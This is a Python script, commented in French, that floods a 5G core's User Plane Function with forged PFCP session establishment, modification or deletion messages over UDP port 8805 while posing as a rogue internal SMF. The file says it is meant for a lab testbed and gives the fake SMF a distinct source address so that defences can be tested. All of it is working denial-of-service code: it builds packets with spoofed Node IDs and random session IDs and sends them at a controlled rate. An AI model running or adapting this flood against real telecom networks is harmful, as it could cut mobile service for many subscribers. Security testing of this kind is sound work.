#!/usr/bin/env python3
"""Attaque PFCP depuis un faux SMF interne (malicious insider), en UDP brut sur N4.

Reproduit, dans le lab, l'inondation du jeu public : requêtes d'établissement ou de
suppression de session PFCP à haut débit vers le serveur PFCP de l'UPF. Pur Python,
aucune dépendance. À lancer uniquement dans l'espace réseau du cœur du testbed.

Usage : attaque_pfcp.py <ip_upf> <estab|del|mod> <duree_s> [débit_msg_s] [ip_source]
L'adresse source (défaut 127.0.0.44) distingue le faux SMF du vrai (127.0.0.4),
pour qu'une contre-mesure puisse le bloquer sans couper le réseau.
"""
import random
import socket
import struct
import sys
import time

PORT = 8805
T_ESTAB, T_MOD, T_DEL = 50, 52, 54


def ie(typ, valeur):
    return struct.pack(">HH", typ, len(valeur)) + valeur


def node_id(ip):
    return ie(60, b"\x00" + socket.inet_aton(ip))  # Node ID de type IPv4


def f_seid(seid, ip):
    return ie(57, b"\x02" + struct.pack(">Q", seid) + socket.inet_aton(ip))  # V4


def message(typ, seq, seid=None, ies=b""):
    # En-tête PFCP (TS 29.244) : version 001, bit S = présence du SEID.
    s = 1 if seid is not None else 0
    flags = (1 << 5) | s
    tete = (struct.pack(">Q", seid) if s else b"") + seq.to_bytes(3, "big") + b"\x00"
    reste = tete + ies  # tout ce qui suit le champ longueur
    return struct.pack(">BBH", flags, typ, len(reste)) + reste


def construire(typ, seq, usurpe):
    if typ == T_ESTAB:  # établissement : pas de SEID, Node ID + F-SEID
        return message(T_ESTAB, seq, None, node_id(usurpe) + f_seid(random.getrandbits(32), usurpe))
    # suppression / modification : SEID cible aléatoire
    return message(typ, seq, random.getrandbits(32), node_id(usurpe))


def main():
    ip_upf, mode, duree = sys.argv[1], sys.argv[2], float(sys.argv[3])
    debit = float(sys.argv[4]) if len(sys.argv) > 4 else 2000.0
    ip_src = sys.argv[5] if len(sys.argv) > 5 else "127.0.0.44"
    typ = {"estab": T_ESTAB, "del": T_DEL, "mod": T_MOD}[mode]
    usurpe = ip_src  # identité du faux SMF, interne au lab
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.bind((ip_src, 0))  # source distinguable du vrai SMF (127.0.0.4)
    except OSError:
        pass
    fin, seq, n = time.time() + duree, random.getrandbits(16), 0
    intervalle = 1.0 / debit
    prochain = time.perf_counter()
    while time.time() < fin:
        try:
            s.sendto(construire(typ, seq & 0xFFFFFF, usurpe), (ip_upf, PORT))
        except OSError:
            pass
        seq += 1
        n += 1
        prochain += intervalle
        d = prochain - time.perf_counter()
        if d > 0:
            time.sleep(d)
    print(f"{mode}: {n} messages en {duree:.0f} s ({n / duree:.0f}/s)")


if __name__ == "__main__":
    main()
